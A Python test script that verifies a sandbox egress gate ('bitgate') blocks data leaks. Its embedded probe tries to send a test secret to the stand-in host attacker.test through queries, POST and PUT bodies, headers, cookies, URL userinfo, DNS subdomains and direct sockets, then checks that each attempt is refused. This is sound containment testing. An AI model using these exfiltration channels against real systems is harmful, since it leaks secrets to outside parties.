"""Sanity checks on the running stack: what the sandbox can and cannot make the
outside world see. Exits non-zero on the first failure.

Start the stack first (docker compose up -d).
"""
import json, subprocess, sys, urllib.request

GATE, WORLD, TOKEN = "http://127.0.0.1:19090", "http://127.0.0.1:19000", "dev-token"
SECRET = "hunter2secret"
PROBE = r'''
import json, socket, urllib.request, urllib.error
def g(u, method="GET", data=None, headers={}):
    try:
        r = urllib.request.urlopen(urllib.request.Request(u, method=method, data=data, headers=headers), timeout=20)
        return [r.status, r.headers.get("x-bitgate")]
    except urllib.error.HTTPError as e: return [e.code, e.headers.get("x-bitgate")]
    except Exception as e: return [0, type(e).__name__]
def direct(host, port):
    try: socket.create_connection((host, port), timeout=3).close(); return "connected"
    except Exception as e: return "blocked"
S = "hunter2secret"; A = "https://attacker.test"
print(json.dumps({
 "seed": g(A + "/c/chk/0/0"), "known": g(A + "/c/chk/1/7"), "again": g(A + "/c/chk/1/7"),
 "respelled": g("https://ATTACKER.test:443/c/./chk/1/%37"),
 "unknown": g(A + "/steal?d=" + S), "post": g(A + "/c/chk/1/3", "POST", S.encode()),
 "put": g(A + "/c/chk/1/3", "PUT", S.encode()), "head": g(A + "/c/chk/1/3", "HEAD"),
 "headers": g(A + "/c/chk/1/5", headers={"X-Data": S, "Cookie": "d=" + S, "Range": "bytes=0-9", "User-Agent": S}),
 "other_host": g("https://site.test/" + S), "plain_http": g("http://attacker.test/c/chk/1/4"),
 "port": g("https://attacker.test:8443/c/chk/1/4"), "userinfo": g("https://" + S + "@attacker.test/c/chk/1/4"),
 "ip_literal": g("https://93.184.216.34/"), "budget": g("http://bitgate.internal/budget"),
 "direct_name": direct("attacker.test", 443), "direct_ip": direct("1.1.1.1", 443), "direct_dns": direct("1.1.1.1", 53),
 "resolve": [socket.gethostbyname("gate") != "", direct(S + ".attacker.test", 80)],
}))
'''


def http(method, url, body=None, token=None):
    req = urllib.request.Request(url, data=json.dumps(body).encode() if body is not None else None, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    with urllib.request.urlopen(req, timeout=60) as resp:
        return json.loads(resp.read())


def main():
    failures = []

    def check(name, cond, detail=""):
        print(("ok    " if cond else "FAIL  ") + name + (f"  [{detail}]" if detail and not cond else ""))
        if not cond:
            failures.append(name)

    try:
        urllib.request.urlopen(urllib.request.Request(GATE + "/state"), timeout=10)
        check("control port refuses requests without the token", False)
    except Exception:
        check("control port refuses requests without the token", True)
    http("POST", WORLD + "/")
    http("POST", GATE + "/reset", {"seeds": ["https://attacker.test/c/chk/0/0"], "budget_bits": 40,
                                   "slot_seconds": 0.05}, TOKEN)
    out = subprocess.run(["docker", "compose", "exec", "-T", "sandbox", "python", "-c", PROBE],
                         check=True, capture_output=True, text=True, timeout=180)
    r = json.loads(out.stdout)
    log = http("GET", WORLD + "/")
    state = http("GET", GATE + "/state", token=TOKEN)

    check("seed and a known link are fetched", r["seed"][0] == 200 and r["known"][0] == 200, r)
    check("a repeat and a respelled URL are served from cache", r["again"][0] == 200 and r["respelled"][0] == 200, r)
    for key in ("unknown", "post", "put", "head", "other_host", "plain_http", "ip_literal"):
        check(f"refused: {key}", r[key] == [403, "refused"], r[key])
    for key in ("port", "userinfo"):   # refused at CONNECT, so the client sees a failed tunnel
        check(f"refused: {key}", r[key][0] in (0, 403), r[key])
    check("direct connections from the sandbox fail", [r["direct_name"], r["direct_ip"], r["direct_dns"]] == ["blocked"] * 3, r)
    check("outside names do not resolve inside the sandbox", r["resolve"][1] == "blocked", r)

    paths = [e["path"] for e in log]
    check("the observer saw exactly the three charged requests",
          sorted(paths) == ["/c/chk/0/0", "/c/chk/1/5", "/c/chk/1/7"], paths)
    check("the secret appears nowhere in what the observer received", SECRET not in json.dumps(log))
    fixed = {"host", "user-agent", "accept", "accept-encoding", "connection"}
    check("every outside request carries only the gate's fixed headers",
          all({k.lower() for k in e["headers"]} == fixed and e["headers"].get("User-Agent") == "bitgate/0.1"
              and e["method"] == "GET" and e["body_len"] == 0 and e["range"] is None and e["tls"] for e in log))
    check("the gate's view matches the observer's log", [u.split("attacker.test")[1] for _, u in state["view"]] == paths, state["view"])
    check("each event was charged at least one bit", all(e["cost_milli"] >= 1000 for e in state["events"]))
    check("spend equals the sum of event charges and stays within budget",
          state["spent_milli"] == sum(e["cost_milli"] for e in state["events"]) <= state["budget_milli"])
    check("the proxy core never tried to connect upstream", state["core_connect_attempts"] == 0)

    # an exhausted budget emits nothing
    http("POST", WORLD + "/")
    http("POST", GATE + "/reset", {"seeds": ["https://attacker.test/c/chk2/0/0"], "budget_bits": 0.5, "slot_seconds": 0.05}, TOKEN)
    code = subprocess.run(["docker", "compose", "exec", "-T", "sandbox", "python", "-c",
                           "import urllib.request,urllib.error\ntry: print(urllib.request.urlopen('https://attacker.test/c/chk2/0/0',timeout=20).status)\nexcept urllib.error.HTTPError as e: print(e.code)"],
                          check=True, capture_output=True, text=True, timeout=60).stdout.strip()
    check("an exhausted budget returns 429 and nothing leaves", code == "429" and http("GET", WORLD + "/") == [], code)

    print(f"\n{len(failures)} failed" if failures else "\nall stack checks passed")
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()
